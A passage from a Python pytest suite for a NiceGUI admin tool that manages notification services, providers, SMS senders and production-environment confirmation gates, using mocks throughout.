        "add_local_key": patch(f"{mod_path}.add_local_key", new_callable=AsyncMock),
        "render_local_keys": patch(f"{mod_path}.render_local_keys", new_callable=AsyncMock),
        "update_provider_detail": patch(f"{mod_path}.update_provider_detail", new_callable=AsyncMock),
        "update_communication_item": patch(f"{mod_path}.update_communication_item", new_callable=AsyncMock),
        "clear_table_data": patch(f"{mod_path}.clear_table_data", new_callable=AsyncMock, return_value=0),
        "CLEARABLE_TABLES": patch(f"{mod_path}.CLEARABLE_TABLES", {}),
        "make_sortable": patch(f"{mod_path}.make_sortable"),
    }
    for attr, p in optional.items():
        if hasattr(module, attr):
            patches.append(p)
    return patches


@contextmanager
def mock_page_ui(mod_path):
    """Mock NiceGUI UI components for an extracted page module."""
    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)

    def _make_mock(*args, **kwargs):
        new_mock = MagicMock()
        new_mock.__enter__ = Mock(return_value=new_mock)
        new_mock.__exit__ = Mock(return_value=False)
        new_mock.classes = MagicMock(return_value=new_mock)
        new_mock.props = MagicMock(return_value=new_mock)
        new_mock.style = MagicMock(return_value=new_mock)
        new_mock.on_click = MagicMock(return_value=new_mock)
        new_mock.on_value_change = MagicMock(return_value=new_mock)
        new_mock.set_options = MagicMock(return_value=new_mock)
        new_mock.on = MagicMock(return_value=new_mock)
        new_mock.add_slot = MagicMock(return_value=new_mock)
        new_mock.refresh = MagicMock()
        new_mock.value = kwargs.get("value", None)
        new_mock.text = ""
        new_mock.visible = True
        return new_mock

    from contextlib import ExitStack

    with ExitStack() as stack:
        for p in _ui_patches(mod_path, _make_mock):
            stack.enter_context(p)
        yield mock_obj


@pytest.mark.asyncio
@pytest.mark.parametrize("notes", ["## [1.0.0] - 2026-11-10\n\n- Thing\n", ""])
async def test_changelog_page(mock_config, notes):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with (
            mock_page_ui("app.ui.pages.changelog"),
            patch("app.ui.pages.changelog.get_version", return_value="1.0.0"),
            patch("app.ui.pages.changelog.get_release_notes", return_value=notes),
            patch("app.ui.pages.changelog.handle_full_sync", new_callable=AsyncMock) as mock_sync,
        ):
            await page_changelog.changelog_page()
            badge_texts = [c.args[0] for c in page_changelog.ui.badge.call_args_list]
            markdown_calls = page_changelog.ui.markdown.call_args_list
            label_texts = [c.args[0] for c in page_changelog.ui.label.call_args_list if c.args]
            refresh_button = page_changelog.build_shell.return_value[2]
            on_click = refresh_button.on_click.call_args.args[0]
            await on_click()
        assert "Running v1.0.0" in badge_texts
        assert mock_sync.await_count == 1
        if notes:
            assert markdown_calls[0].args[0] == notes
        else:
            assert not markdown_calls
            assert "No changelog is available in this build." in label_texts
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_dashboard_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.dashboard"):
            await page_dashboard.dashboard_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_dashboard_page_passes_encryption_to_list_users(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    original_encryption = _st.encryption
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.encryption = MagicMock()
    try:
        with (
            mock_page_ui("app.ui.pages.dashboard"),
            patch("app.ui.pages.dashboard.get_view_environment", return_value="development"),
            patch("app.ui.pages.dashboard.list_users", new_callable=AsyncMock, return_value=[]) as mock_list_users,
        ):
            await page_dashboard.dashboard_page()
        mock_list_users.assert_awaited_once_with("development", encryption=_st.encryption)
    finally:
        _st.config = original
        _st.state = original_state
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_services_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.service_search_query = ""
    try:
        with mock_page_ui("app.ui.pages.services"):
            with patch.object(page_services, "services_table", new_callable=AsyncMock):
                await page_services.services_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_services_table_func(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.service_search_query = ""

    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)
    mock_obj.add_slot = MagicMock(return_value=mock_obj)
    mock_obj.on = MagicMock(return_value=mock_obj)

    try:
        with (
            patch(
                "app.ui.pages.services.list_services",
                new_callable=AsyncMock,
                return_value=[],
            ),
            patch(
                "app.ui.pages.services.count_active_api_keys_by_service",
                new_callable=AsyncMock,
                return_value={},
            ),
            patch("app.ui.pages.services.count_sms_senders_by_service", new_callable=AsyncMock, return_value={}),
            patch("app.ui.pages.services.ui.table", return_value=mock_obj),
            patch("app.ui.pages.services.ui.row", return_value=mock_obj),
            patch("app.ui.pages.services.ui.button", return_value=mock_obj),
            patch("app.ui.pages.services.ui.space"),
            patch("app.ui.pages.services.add_copyable_slots"),
            patch("app.ui.pages.services.add_export_button"),
        ):
            await page_services.services_table.func(lambda: None)
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_services_table_func_with_selection(initialized_db, mock_config):
    """services_table renders edit button and selection mode when given selected_service."""
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.service_search_query = ""

    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)
    mock_obj.add_slot = MagicMock(return_value=mock_obj)
    mock_obj.on = MagicMock(return_value=mock_obj)

    selected_service: dict = {"id": "old-value"}

    try:
        with (
            patch(
                "app.ui.pages.services.list_services",
                new_callable=AsyncMock,
                return_value=[],
            ),
            patch(
                "app.ui.pages.services.count_active_api_keys_by_service",
                new_callable=AsyncMock,
                return_value={},
            ),
            patch("app.ui.pages.services.count_sms_senders_by_service", new_callable=AsyncMock, return_value={}),
            patch("app.ui.pages.services.ui.table", return_value=mock_obj),
            patch("app.ui.pages.services.ui.row", return_value=mock_obj),
            patch("app.ui.pages.services.ui.button", return_value=mock_obj),
            patch("app.ui.pages.services.ui.space"),
            patch("app.ui.pages.services.add_copyable_slots"),
            patch("app.ui.pages.services.add_export_button"),
        ):
            await page_services.services_table.func(lambda: None, selected_service, lambda: None)
            # selected_service should be cleared on refresh
            assert selected_service == {}
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.parametrize(
    ("current", "selected", "expected"),
    [
        ("ci-1", None, (False, "ci-1")),  # nothing picked
        ("ci-1", "ci-1", (False, "ci-1")),  # unchanged
        ("CI-1", "ci-1", (False, "ci-1")),  # unchanged, case only
        (None, page_templates.NO_SELECTION, (False, None)),  # already none
        (None, "ci-2", (True, "ci-2")),  # add
        ("ci-1", "ci-2", (True, "ci-2")),  # change
        ("ci-1", page_templates.NO_SELECTION, (True, None)),  # remove
    ],
)
def test_templates_resolve_selection_change(current, selected, expected):
    assert page_templates.resolve_selection_change(current, selected) == expected


def _prov(pid, name, ntype="sms", active=True, priority=10, identifier="ident"):
    from app.models import ProviderDetail

    return ProviderDetail(
        id=pid,
        environment="dev",
        display_name=name,
        notification_type=ntype,
        active=active,
        priority=priority,
        identifier=identifier,
    )


def test_templates_provider_label():
    providers = {"p1": _prov("p1", "Twilio"), "p2": _prov("p2", None), "p3": _prov("p3", "Old", active=False)}
    label = page_templates.provider_label
    assert label("p1", "p3", providers) == "Twilio"  # template wins over service
    assert label("p2", None, providers) == "p2"  # no display name
    assert label("gone", None, providers) == "gone"  # not cached
    assert label("p3", None, providers) == "Old (inactive)"
    assert label(None, "p1", providers) == "Service: Twilio"
    assert label(None, "p3", providers) == "Service: Old (inactive)"
    assert label(None, None, providers) == page_templates.NO_PROVIDER_LABEL


def test_templates_service_provider_id():
    from app.models import Service

    svc = Service(id="s", environment="dev", name="S", email_provider_id="pe", sms_provider_id="ps")
    assert page_templates.service_provider_id(svc, "email") == "pe"
    assert page_templates.service_provider_id(svc, "sms") == "ps"
    assert page_templates.service_provider_id(svc, "letter") is None
    assert page_templates.service_provider_id(None, "sms") is None
    assert page_templates.service_provider_id({"sms_provider_id": "ps"}, "sms") == "ps"  # live API dict
    assert page_templates.service_provider_id({}, "email") is None


def test_templates_provider_options_filters_type_and_inactive_and_sorts_by_priority():
    providers = [
        _prov("p1", "Low", priority=20, identifier="low"),
        _prov("p2", "High", priority=5, identifier="high"),
        _prov("p3", "Off", active=False),
        _prov("p4", "SES", ntype="email"),
        _prov("p5", None, priority=None, identifier="anon"),
    ]
    options = page_templates.provider_options(providers, "sms", "p1")
    assert list(options) == [page_templates.NO_SELECTION, "p2", "p1", "p5"]
    assert options[page_templates.NO_SELECTION] == "Remove (use service provider: Low)"
    assert options["p2"] == "High (high)"
    assert options["p5"] == "anon (anon)"


def test_templates_provider_options_hides_remove_without_service_provider():
    assert page_templates.NO_SELECTION not in page_templates.provider_options([_prov("p1", "A")], "sms", None)


@pytest.mark.parametrize(
    ("resp", "provider_id", "expected"),
    [
        ({"data": {"provider_id": "P1"}}, "p1", True),
        ({"data": {"provider_id": None}}, None, True),
        ({"data": {"provider_id": "p2"}}, "p1", False),  # API kept the old value
        ({"data": {"id": "t1"}}, "p1", False),  # key missing: can't confirm
        ({"data": None}, "p1", False),
        (None, "p1", False),
    ],
)
def test_templates_provider_update_confirmed(resp, provider_id, expected):
    assert page_templates.provider_update_confirmed(resp, provider_id) is expected


@pytest.mark.asyncio
async def test_templates_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.templates"):
            await page_templates.templates_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_api_keys_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.api_keys"):
            await page_api_keys.api_keys_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_api_key_emails_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.api_key_service"):
            await page_api_key_service.api_key_emails_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_users_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.users"):
            await page_users.users_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_users_page_passes_encryption_to_list_users(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    original_encryption = _st.encryption
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.encryption = MagicMock()
    try:
        with (
            mock_page_ui("app.ui.pages.users"),
            patch("app.ui.pages.users.get_view_environment", return_value="development"),
            patch("app.ui.pages.users.list_users", new_callable=AsyncMock, return_value=[]) as mock_list_users,
        ):
            await page_users.users_page()
        mock_list_users.assert_awaited_once_with("development", encryption=_st.encryption)
    finally:
        _st.config = original
        _st.state = original_state
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_sms_senders_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.sms_senders"):
            await page_sms_senders.sms_senders_page()
    finally:
        _st.config = original
        _st.state = original_state


def _http_status_error(status_code: int) -> httpx.HTTPStatusError:
    request = httpx.Request("GET", "https://example.test/service/svc-1/sms-sender")
    response = httpx.Response(status_code, request=request)
    return httpx.HTTPStatusError(f"{status_code}", request=request, response=response)


@pytest.mark.asyncio
async def test_service_has_active_sms_senders_true_when_active_sender_exists():
    api = AsyncMock()
    api.get_sms_senders.return_value = [{"id": "s1", "archived": False, "is_default": True}]
    assert await page_sms_senders.service_has_active_sms_senders(api, "svc-1") is True
    api.get_sms_senders.assert_awaited_once_with("svc-1")


@pytest.mark.asyncio
async def test_service_has_active_sms_senders_false_when_empty():
    api = AsyncMock()
    api.get_sms_senders.return_value = []
    assert await page_sms_senders.service_has_active_sms_senders(api, "svc-1") is False


@pytest.mark.asyncio
async def test_service_has_active_sms_senders_ignores_archived():
    api = AsyncMock()
    api.get_sms_senders.return_value = [{"id": "s1", "archived": True, "is_default": True}]
    assert await page_sms_senders.service_has_active_sms_senders(api, "svc-1") is False


@pytest.mark.asyncio
async def test_service_has_active_sms_senders_false_on_404():
    api = AsyncMock()
    api.get_sms_senders.side_effect = _http_status_error(404)
    assert await page_sms_senders.service_has_active_sms_senders(api, "svc-1") is False


@pytest.mark.asyncio
async def test_service_has_active_sms_senders_reraises_other_errors():
    api = AsyncMock()
    api.get_sms_senders.side_effect = _http_status_error(500)
    with pytest.raises(httpx.HTTPStatusError):
        await page_sms_senders.service_has_active_sms_senders(api, "svc-1")


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "cached, expected",
    [
        ([], False),
        ([SimpleNamespace(archived=True)], False),
        ([SimpleNamespace(archived=True), SimpleNamespace(archived=False)], True),
    ],
)
async def test_cached_service_has_active_sms_senders(cached, expected):
    with patch("app.ui.pages.sms_senders.list_sms_senders", new_callable=AsyncMock, return_value=cached) as mock_list:
        result = await page_sms_senders.cached_service_has_active_sms_senders("svc-1", "development")
    assert result is expected
    mock_list.assert_awaited_once_with("svc-1", environment="development")


@pytest.mark.asyncio
async def test_provider_details_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.provider_details"):
            await page_provider_details.provider_details_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_communication_items_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.comm_items"):
            await page_comm_items.communication_items_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.parametrize(
    ("query", "expected"),
    [("abc", True), ("widget", True), ("42", True), ("nope", False), ("4", True)],
)
def test_comm_items_matches_search(query, expected):
    item = SimpleNamespace(id="ABC-123", name="Widget Alerts", va_profile_item_id=42)
    assert page_comm_items.matches_search(item, query) is expected


def test_comm_items_matches_search_handles_missing_fields():
    item = SimpleNamespace(id=None, name=None, va_profile_item_id=None)
    assert page_comm_items.matches_search(item, "x") is False


def test_comm_items_validate_new_item_accepts_and_normalizes():
    assert page_comm_items.validate_new_item("  Alerts ", 5.0) == ("Alerts", 5)
    assert page_comm_items.validate_new_item("x" * 255, 2**31 - 1) == ("x" * 255, 2**31 - 1)


@pytest.mark.parametrize(
    ("name", "va_id", "message"),
    [
        (None, 1, "Name is required"),
        ("   ", 1, "Name is required"),
        ("x" * 256, 1, "Name is required"),
        ("ok", None, "whole number"),
        ("ok", 1.5, "whole number"),
        ("ok", 0, "between 1 and"),
        ("ok", 2**31, "between 1 and"),
    ],
)
def test_comm_items_validate_new_item_rejects(name, va_id, message):
    with pytest.raises(ValueError, match=message):
        page_comm_items.validate_new_item(name, va_id)


@pytest.mark.asyncio
async def test_inbound_numbers_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.inbound_numbers"):
            await page_inbound_numbers.inbound_numbers_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_service_callbacks_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.service_callbacks"):
            await page_service_callbacks.service_callbacks_page()
    finally:
        _st.config = original
        _st.state = original_state


def test_service_callbacks_page_uses_shared_format_statuses():
    from app.ui.callback_helpers import format_statuses

    assert page_service_callbacks.format_statuses is format_statuses


def test_service_callbacks_page_uses_shared_pure_helpers():
    # These are pure and unit-tested in tests/test_callback_helpers.py. Re-inlining any of
    # them into the page would put the logic back behind a `# pragma: no cover`.
    from app.ui.callback_helpers import (
        create_statuses_default,
        edit_statuses_control_state,
        resolve_row_environment,
    )

    assert page_service_callbacks.resolve_row_environment is resolve_row_environment
    assert page_service_callbacks.edit_statuses_control_state is edit_statuses_control_state
    assert page_service_callbacks.create_statuses_default is create_statuses_default


def test_service_callbacks_unknown_environment_message_names_the_remedy():
    assert "Sync Service Callbacks" in page_service_callbacks.UNKNOWN_ENVIRONMENT_MESSAGE


@pytest.mark.asyncio
async def test_send_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.send"):
            await page_send.send_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_bulk_send_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with mock_page_ui("app.ui.pages.bulk_send"):
            await page_bulk_send.bulk_send_page()
    finally:
        _st.config = original
        _st.state = original_state


@pytest.mark.asyncio
async def test_bulk_send_page_passes_encryption_to_list_users(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    original_encryption = _st.encryption
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.encryption = MagicMock()

    send_all_callback = None

    def make_component() -> MagicMock:
        component = MagicMock()
        component.__enter__ = Mock(return_value=component)
        component.__exit__ = Mock(return_value=False)
        component.classes = MagicMock(return_value=component)
        component.props = MagicMock(return_value=component)
        component.on_click = MagicMock(return_value=component)
        component.on_value_change = MagicMock(return_value=component)
        component.set_options = MagicMock(return_value=component)
        component.on = MagicMock(return_value=component)
        component.add_slot = MagicMock(return_value=component)
        component.refresh = MagicMock()
        component.text = ""
        component.value = None
        return component

    def capture_select(options=None, value=None, label=None, **_kwargs):
        component = make_component()
        component.value = value
        if label == "Service":
            component.value = "svc-1"
        elif label == "API Key":
            component.value = "key-1"
        elif label == "Template":
            component.value = "tmpl-1"
        return component

    def capture_button(label, **kwargs):
        nonlocal send_all_callback
        if label == "Send to ALL":
            send_all_callback = kwargs.get("on_click")
        return make_component()

    mock_user = SimpleNamespace(
        id="user-1",
        email_address="user@example.com",
        state="active",
        blocked=False,
    )
    mock_api = MagicMock()
    mock_api.send_notification = AsyncMock(return_value={"id": "ok"})
    mock_service = SimpleNamespace(id="svc-1", name="Service 1", environment="development")
    mock_key = SimpleNamespace(id="key-1", key_name="key-1", api_key_id=None)
    mock_template = SimpleNamespace(id="tmpl-1", name="Template 1", subject=None, content=None)

    try:
        with (
            mock_page_ui("app.ui.pages.bulk_send"),
            patch("app.ui.pages.bulk_send.ui.select", side_effect=capture_select),
            patch("app.ui.pages.bulk_send.ui.button", side_effect=capture_button),
            patch("app.ui.pages.bulk_send.list_services", new_callable=AsyncMock, return_value=[mock_service]),
            patch("app.ui.pages.bulk_send.list_local_keys", new_callable=AsyncMock, return_value=[mock_key]),
            patch("app.ui.pages.bulk_send.list_templates", new_callable=AsyncMock, return_value=[mock_template]),
            patch(
                "app.ui.pages.bulk_send.list_users", new_callable=AsyncMock, return_value=[mock_user]
            ) as mock_list_users,
            patch("app.ui.pages.bulk_send.resolve_local_key", new_callable=AsyncMock, return_value="secret"),
            patch("app.ui.pages.bulk_send.build_api_client", new_callable=AsyncMock, return_value=mock_api),
            patch("app.ui.pages.bulk_send.open", create=True),
            patch("app.ui.pages.bulk_send.json.dump"),
        ):
            await page_bulk_send.bulk_send_page()
            assert send_all_callback is not None
            await send_all_callback()
        mock_list_users.assert_awaited_once_with("development", encryption=_st.encryption)
    finally:
        _st.config = original
        _st.state = original_state
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_settings_page(initialized_db, mock_config):
    original = _st.config
    original_state = _st.state
    original_encryption = _st.encryption
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.encryption = EncryptionManager(mock_config.master_key, salt_provider=DbSaltProvider())
    try:
        with mock_page_ui("app.ui.pages.settings_page"):
            await page_settings.settings_page()
    finally:
        _st.config = original
        _st.state = original_state
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_render_local_keys_func(initialized_db, mock_config):
    original = _st.config
    _st.config = mock_config

    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)
    mock_obj.add_slot = MagicMock(return_value=mock_obj)
    mock_obj.on = MagicMock(return_value=mock_obj)

    try:
        with (
            patch(
                "app.ui.pages.settings_page.list_local_keys",
                new_callable=AsyncMock,
                return_value=[],
            ),
            patch("app.ui.pages.settings_page.ui.table", return_value=mock_obj),
            patch("app.ui.pages.settings_page.ui.row", return_value=mock_obj),
            patch("app.ui.pages.settings_page.add_copyable_slots"),
            patch("app.ui.pages.settings_page.add_export_button"),
        ):
            await page_settings.render_local_keys.func()
    finally:
        _st.config = original


def test_ui_run_guard():
    """Test that main module imports correctly and pages are registered."""

    # After Phase 3B, pages live in app.ui.pages.*; main.py is just the entry point.
    assert hasattr(page_api_keys, "api_keys_page")


# ===================================================================
# Re-raise tests for non-401 HTTPStatusError in sync handlers
# ===================================================================


@pytest.mark.asyncio
async def test_handle_full_sync_reraises_non_401(initialized_db, mock_config):
    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.config.use_mock_api = True
    _st.state = _make_sync_test_state()
    mock_status_badge, mock_sync_label = _make_mock_badges()

    mock_response = MagicMock()
    mock_response.status_code = 500
    exc = httpx.HTTPStatusError("Server Error", request=MagicMock(), response=mock_response)

    try:
        with (
            patch.object(_st, "build_api_client", new_callable=AsyncMock) as mock_build,
            patch.object(_st, "refresh_status_badge", new_callable=AsyncMock),
        ):
            mock_manager = AsyncMock()
            mock_manager.sync_all = AsyncMock(side_effect=exc)
            mock_build.return_value = AsyncMock()
            with patch("app.ui.sync_handlers.SyncManager", return_value=mock_manager):
                # Exceptions are caught by asyncio.gather with return_exceptions
                await sync_handlers.handle_full_sync(mock_status_badge, mock_sync_label)
                # Should show failure in label
                assert "failed" in mock_sync_label.text
    finally:
        _st.config = original_config
        _st.state = original_state


@pytest.mark.asyncio
async def test_sync_for_environment_passes_encryption_to_sync_manager(initialized_db, mock_config):
    original_config = _st.config
    original_state = _st.state
    original_encryption = _st.encryption
    _st.config = mock_config
    _st.config.use_mock_api = True
    _st.state = _make_sync_test_state()
    _st.encryption = MagicMock()
    mock_sync_label = MagicMock()
    mock_sync_label.text = ""

    try:
        with (
            patch.object(_st, "ensure_admin_auth", new_callable=AsyncMock, return_value=True),
            patch.object(_st, "build_api_client", new_callable=AsyncMock, return_value=AsyncMock()) as mock_build,
            patch("app.ui.sync_handlers.SyncManager") as mock_sync_manager_cls,
        ):
            from app.sync import SyncProgress, SyncResult

            mock_manager = MagicMock()
            ok_result = SyncResult()
            ok_result.add_success()
            mock_manager.sync_users = AsyncMock(return_value=ok_result)
            mock_sync_manager_cls.return_value = mock_manager

            result = await sync_handlers._sync_for_environment(
                "development",
                ["sync_users"],
                mock_sync_label,
                SyncProgress(AsyncMock()),
            )

        assert result.success_count == 1
        mock_build.assert_awaited_once_with("development")
        mock_sync_manager_cls.assert_called_once_with(
            mock_build.return_value,
            _st.config.max_concurrency,
            environment="development",
            encryption=_st.encryption,
        )
    finally:
        _st.config = original_config
        _st.state = original_state
        _st.encryption = original_encryption


# ===================================================================
# services_table with search query to cover line 889
# ===================================================================


@pytest.mark.asyncio
async def test_services_table_with_search_query(initialized_db, mock_config):
    """Test services_table filtering when service_search_query is set."""

    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.service_search_query = "test-service"

    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)
    mock_obj.add_slot = MagicMock(return_value=mock_obj)
    mock_obj.on = MagicMock(return_value=mock_obj)

    try:
        with (
            patch(
                "app.ui.pages.services.list_services",
                new_callable=AsyncMock,
                return_value=[],
            ),
            patch(
                "app.ui.pages.services.count_active_api_keys_by_service",
                new_callable=AsyncMock,
                return_value={},
            ),
            patch("app.ui.pages.services.count_sms_senders_by_service", new_callable=AsyncMock, return_value={}),
            patch("app.ui.pages.services.ui.table", return_value=mock_obj),
            patch("app.ui.pages.services.ui.row", return_value=mock_obj),
            patch("app.ui.pages.services.ui.button", return_value=mock_obj),
            patch("app.ui.pages.services.ui.space"),
            patch("app.ui.pages.services.add_copyable_slots"),
            patch("app.ui.pages.services.add_export_button"),
        ):
            await page_services.services_table.func(lambda: None)
    finally:
        _st.config = original
        _st.state = original_state
        _st.service_search_query = ""


class TestRawBaseUrlAndProtection:
    @pytest.mark.asyncio
    async def test_raw_base_url_falls_back_to_config(self, initialized_db):
        with patch.object(_st.config, "api_hosts", {"production": "https://api.notifications.va.gov"}):
            assert await _st.get_raw_base_url("production") == "https://api.notifications.va.gov"

    @pytest.mark.asyncio
    async def test_raw_base_url_prefers_the_db_setting(self, initialized_db):
        from app.repository import set_setting

        await set_setting("base_url_production", "https://override.example.com")
        with patch.object(_st.config, "api_hosts", {"production": "https://api.notifications.va.gov"}):
            assert await _st.get_raw_base_url("production") == "https://override.example.com"

    @pytest.mark.asyncio
    async def test_raw_base_url_is_not_container_remapped(self, initialized_db):
        with (
            patch.object(_st.config, "api_hosts", {"local": "http://localhost:6011"}),
            patch.object(_st.config, "container_host", "host.docker.internal"),
        ):
            assert await _st.get_raw_base_url("local") == "http://localhost:6011"

    @pytest.mark.asyncio
    async def test_raw_base_url_missing(self, initialized_db):
        with patch.object(_st.config, "api_hosts", {}):
            assert await _st.get_raw_base_url("nope") is None

    @pytest.mark.asyncio
    async def test_is_env_protected_true_for_production(self, initialized_db):
        with patch.object(_st.config, "non_production_environments", DEFAULT_NON_PRODUCTION_ENVIRONMENTS):
            assert await _st.is_env_protected("production") is True

    @pytest.mark.asyncio
    async def test_is_env_protected_false_for_a_listed_environment(self, initialized_db):
        with patch.object(_st.config, "non_production_environments", DEFAULT_NON_PRODUCTION_ENVIRONMENTS):
            assert await _st.is_env_protected("development") is False

    @pytest.mark.asyncio
    async def test_is_env_protected_fails_closed_on_an_unlisted_environment(self, initialized_db):
        with patch.object(_st.config, "non_production_environments", DEFAULT_NON_PRODUCTION_ENVIRONMENTS):
            assert await _st.is_env_protected("mystery") is True

    @pytest.mark.asyncio
    async def test_is_env_protected_reads_the_configured_allowlist(self, initialized_db):
        with patch.object(_st.config, "non_production_environments", {"qa"}):
            assert await _st.is_env_protected("qa") is False
            assert await _st.is_env_protected("development") is True

    @pytest.mark.asyncio
    async def test_is_env_protected_ignores_the_base_url_entirely(self, initialized_db):
        """H1 regression, at the state layer.

        A GovCloud production API reached through an SSH or ``kubectl port-forward``
        tunnel answers on localhost. The previous implementation read the base URL and
        returned False here, deleting the whole CRITICAL confirmation gate. The URL is
        now irrelevant: ``gov`` is not on the allowlist, so it stays protected.
        """
        from app.repository import set_setting

        await set_setting("base_url_gov", "http://localhost:6011")
        with patch.object(_st.config, "non_production_environments", DEFAULT_NON_PRODUCTION_ENVIRONMENTS):
            assert await _st.get_raw_base_url("gov") == "http://localhost:6011"
            assert await _st.is_env_protected("gov") is True

    @pytest.mark.asyncio
    async def test_is_env_protected_does_not_consult_use_mock_api(self, initialized_db):
        """Mock mode must not disarm the CRITICAL path, or it can never be rehearsed."""
        with (
            patch.object(_st.config, "non_production_environments", DEFAULT_NON_PRODUCTION_ENVIRONMENTS),
            patch.object(_st.config, "use_mock_api", True),
        ):
            assert await _st.is_env_protected("production") is True
            assert await _st.is_env_protected("development") is False


@pytest.mark.asyncio
async def test_services_table_renders_permissions_untruncated(initialized_db, mock_config):
    """The permissions cell must be the full, readable list.

    The other services_table tests feed list_services an empty list, so the row-mapping
    comprehension never executes -- statement coverage of that block is an illusion.
    """
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.service_search_query = ""

    permission_values = ["email", "sms", "international_sms", "letter", "inbound_sms"]
    raw = json.dumps(permission_values)
    assert len(raw) > 50, "fixture must exceed the old 50-character truncation threshold"

    row = SimpleNamespace(
        id="svc-1",
        environment="development",
        name="VEText",
        active=True,
        restricted=False,
        message_limit=1000,
        rate_limit=100,
        research_mode=False,
        count_as_live=True,
        permissions=raw,
    )

    captured: list = []

    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)
    mock_obj.add_slot = MagicMock(return_value=mock_obj)
    mock_obj.on = MagicMock(return_value=mock_obj)

    try:
        with (
            patch("app.ui.pages.services.list_services", new_callable=AsyncMock, return_value=[row]),
            patch(
